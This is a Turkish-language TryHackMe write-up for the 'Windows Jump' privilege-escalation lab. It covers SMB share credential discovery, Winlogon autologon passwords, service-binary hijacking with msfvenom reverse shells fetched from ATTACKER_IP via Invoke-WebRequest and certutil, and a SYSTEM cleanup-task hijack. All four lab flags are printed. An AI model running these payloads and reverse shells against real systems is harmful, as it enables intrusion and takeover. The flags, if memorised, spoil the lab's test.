# TryHackMe – Windows Jump

> **Room:** Windows Jump  
> **Category:** Privilege Escalation  
> **Target:** Windows  
> **Attack Chain:** `guest → thmuser → notadmin → svcadmin → SYSTEM`

---

# 1. Enumeration

İlk olarak hedef makinedeki açık portları ve çalışan servisleri belirlemek için Nmap taraması gerçekleştiriyoruz.

```bash
nmap -sC -sV -T5 <TARGET_IP>
```

Tarama sonucunda:

```text
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  http
```

Burada özellikle **445/SMB** portu dikkat çekiyor. SMB üzerinden erişilebilen paylaşımları kontrol ediyoruz.

---

# 2. Guest → thmuser

## SMB Share Enumeration

Guest hesabıyla SMB share'lerini listeliyoruz:

```bash
smbclient -L //<TARGET_IP>/ -U guest%
```

Çıktıda:

```text
ADMIN$
C$
IPC$
Public
```

paylaşımlarını görüyoruz.

`Public` paylaşımına anonymous olarak bağlanıyoruz:

```bash
smbclient //<TARGET_IP>/public -N
```

İçeriği kontrol ediyoruz:

```text
smb: \> ls
```

Sonuçta:

```text
welcome.txt
```

dosyasını görüyoruz.

### Neden?

Public share içerisinde herkes tarafından okunabilen bir dosya bulunması, sistem hakkında bilgi veya credential gibi hassas bilgilerin yanlışlıkla bırakılmış olabileceğini düşündürüyor.

Bu nedenle dosyayı indirip içeriğini kontrol ediyoruz:

```text
smb: \> get welcome.txt
```

Kali üzerinde:

```bash
cat welcome.txt
```

Çıktı:

```text
Welcome to CORP-NET.
New employee default credentials
================================
Username : thmuser
Password : Password1!
Please change your password after first login.
```

Buradan doğrudan kullanılabilir credential elde ediyoruz:

```text
Username: thmuser
Password: Password1!
```

Böylece guest erişiminden `thmuser` hesabına geçebiliriz.

---

## RDP ile thmuser

Nmap sonucunda 3389/RDP portunun açık olduğunu görmüştük.

Elde ettiğimiz credential'ları kullanarak RDP bağlantısı kuruyoruz:

```bash
xfreerdp /dynamic-resolution +clipboard /cert:ignore \
/v:<TARGET_IP> /u:thmuser /p:'Password1!'
```

Bağlantıdan sonra kullanıcıyı doğruluyoruz:

```cmd
whoami
```

```text
privesc\thmuser
```

---

## flag1.txt

İlk flag'i bulmak için Desktop dizinine geçiyoruz:

```cmd
cd C:\Users\thmuser\Desktop
dir
```

Burada `flag1.txt` bulunuyor.

```cmd
type flag1.txt
```

```text
THM{5mb_cr3d5_1n_th3_5h4r3}
```

---

# 3. thmuser → notadmin

Artık `thmuser` olarak sistemdeyiz.

Bir sonraki hedefimiz `notadmin`.

Windows privilege escalation sırasında sistemde credential'ların yanlışlıkla bırakılmış olabileceği alanları kontrol etmek mantıklı bir sonraki adımdır.

Özellikle Winlogon Registry anahtarını inceliyoruz:

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

Çıktıda:

```text
AutoAdminLogon    REG_SZ    1
DefaultUserName   REG_SZ    notadmin
DefaultPassword   REG_SZ    P@ssw0rd!
```

değerlerini görüyoruz.

### Neden?

`AutoAdminLogon` değerinin aktif olması ve `DefaultUserName` ile `DefaultPassword` değerlerinin Registry içerisinde bulunması, sistemin otomatik giriş için kullandığı credential'ların açık şekilde tutulduğunu gösteriyor.

Dolayısıyla `notadmin` hesabının credential'larını doğrudan elde etmiş oluyoruz:

```text
Username: notadmin
Password: P@ssw0rd!
```

Bu credential'ları kullanarak `notadmin` hesabıyla yeni bir CMD başlatıyoruz:

```cmd
runas /user:notadmin cmd
```

Ardından kullanıcıyı doğruluyoruz:

```cmd
whoami
```

```text
Privesc\notadmin
```

Böylece:

```text
thmuser → notadmin
```

geçişini gerçekleştiriyoruz.

---

## flag2.txt

`notadmin` kullanıcısının Desktop dizinine geçiyoruz:

```cmd
cd C:\Users\notadmin\Desktop
dir
```

Flag'i okuyoruz:

```cmd
type flag2.txt
```

```text
THM{w1nl0g0n_cr3ds_3xp0s3d}
```

---

# 4. notadmin → svcadmin

Sıradaki hedefimiz `svcadmin`.

Windows üzerinde privilege escalation araştırırken servislerin hangi kullanıcı hesabı altında çalıştığını kontrol etmek önemlidir.

Özellikle yüksek yetkili bir kullanıcı tarafından çalışan ve binary'si değiştirilebilen servisler privilege escalation sağlayabilir.

PowerShell üzerinden `svcadmin` hesabıyla çalışan servisleri arıyoruz:

```powershell
Get-WmiObject Win32_Service |
Where-Object {$_.StartName -like "svcadmin"} |
Select-Object Name, StartName, PathName, State
```

Çıktı:

```text
Name       StartName    PathName
THMSvc     .\svcadmin   C:\Windows\THMSVC\svc.exe
```

Burada `THMSvc` servisinin:

```text
C:\Windows\THMSVC\svc.exe
```

binary'sini `svcadmin` hesabı altında çalıştırdığını görüyoruz.

### Neden?

Servisin çalıştırdığı binary'yi değiştirebiliyorsak, servisin normal executable'ı yerine kendi payload'ımızı çalıştırmasını sağlayabiliriz.

Servis `svcadmin` hesabıyla çalıştığı için payload da aynı kullanıcı yetkileriyle çalışacaktır.

---

## Service Payload

Kali üzerinde Windows service formatında reverse shell payload oluşturuyoruz:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
LHOST=<ATTACKER_IP> LPORT=4445 \
-f exe-service -o svc.exe
```

Payload'ın bağlantısını almak için listener açıyoruz:

```bash
nc -lvnp 4445
```

Payload'ı hedef makineye aktarabilmek için Kali üzerinde HTTP server başlatıyoruz:

```bash
python3 -m http.server 8000
```

Windows tarafında payload'ı indiriyoruz:

```powershell
Invoke-WebRequest -Uri http://<ATTACKER_IP>:8000/svc.exe `
-OutFile C:\Windows\THMSVC\svc.exe
```

Ardından servisi başlatıyoruz:

```cmd
sc.exe start THMSvc
```

Servisin çalıştığını görüyoruz:

```text
SERVICE_NAME: THMSvc
STATE : 4 RUNNING
```

Listener tarafında bağlantı geldiğinde kullanıcıyı kontrol ediyoruz:

```cmd
whoami
```

```text
privesc\svcadmin
```

Böylece:

```text
notadmin → svcadmin
```

geçişini gerçekleştiriyoruz.

---

# 5. flag3.txt

`svcadmin` kullanıcısının Desktop dizinine geçiyoruz:

```cmd
cd C:\Users\svcadmin\Desktop
dir
```

Flag'i okuyoruz:

```cmd
type flag3.txt
```

```text
THM{s3rv1c3_b1n4ry_h1j4ck3d}
```

---

# 6. svcadmin → SYSTEM

Artık `svcadmin` olarak sistemdeyiz ve son hedefimiz `SYSTEM`.

Bu aşamada sistemdeki privilege escalation fırsatlarını enumerate etmek için WinPEAS kullanıyoruz.

### Neden?

WinPEAS; servisler, scheduled task'lar, dosya izinleri ve çeşitli Windows misconfiguration'larını kontrol ederek yüksek yetkiye çıkabileceğimiz noktaları hızlıca belirlememize yardımcı oluyor.

WinPEAS'i hedef makineye aktarıyoruz:

```powershell
Invoke-WebRequest -Uri http://<ATTACKER_IP>:8000/winPEASx64.exe `
-OutFile C:\Windows\Tasks\winpeas.exe
```

Çalıştırıp çıktıyı dosyaya kaydediyoruz:

```cmd
C:\Windows\Tasks\winpeas.exe > C:\Windows\Tasks\winpeas_output.txt 2>&1
```

Enumeration sonucunda `C:\Windows\Tasks` altında kullanılabilir bir cleanup mekanizması olduğunu görüyoruz.

---

## SYSTEM Payload

SYSTEM tarafından çalıştırılabilecek cleanup mekanizmasını kullanabilmek için reverse shell payload hazırlıyoruz.

Kali üzerinde:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
LHOST=<ATTACKER_IP> LPORT=4446 \
-f exe -o yildirim.exe
```

Listener:

```bash
nc -lvnp 4446
```

Payload'ı HTTP server üzerinden sunuyoruz:

```bash
python3 -m http.server 8000
```

Windows tarafında payload'ı indiriyoruz:

```cmd
certutil -urlcache -split -f \
http://<ATTACKER_IP>:8000/yildirim.exe \
C:\Windows\Tasks\yildirim.exe
```

Ardından cleanup mekanizmasının çalıştıracağı batch dosyasını oluşturuyoruz:

```cmd
echo C:\Windows\Tasks\yildirim.exe > C:\Windows\Tasks\cleanup.bat
```

### Neden?

Buradaki amaç cleanup mekanizmasının çalıştırdığı işlemi kendi payload'ımızla değiştirmek.

Eğer cleanup görevi SYSTEM yetkisiyle çalışıyorsa, bizim payload'ımız da aynı yetki seviyesinde çalışacaktır.

Task tetiklendikten sonra listener'a bağlantı geliyor.

Kullanıcıyı kontrol ediyoruz:

```cmd
whoami
```

```text
nt authority\system
```

Böylece:

```text
svcadmin → SYSTEM
```

geçişini tamamlıyoruz.

---

# 7. flag4.txt

SYSTEM shell elde ettikten sonra `C:\` dizinine geçiyoruz:

```cmd
cd C:\
dir
```

Burada:

```text
flag4.txt
```

dosyasını görüyoruz.

Flag'i okuyoruz:

```cmd
type flag4.txt
```

```text
THM{t4sk_wr1t3_t0_SYST3M}
```

---

# Flags

## flag1.txt

```text
THM{5mb_cr3d5_1n_th3_5h4r3}
```

## flag2.txt

```text
THM{w1nl0g0n_cr3ds_3xp0s3d}
```

## flag3.txt

```text
THM{s3rv1c3_b1n4ry_h1j4ck3d}
```

## flag4.txt

```text
THM{t4sk_wr1t3_t0_SYST3M}
```
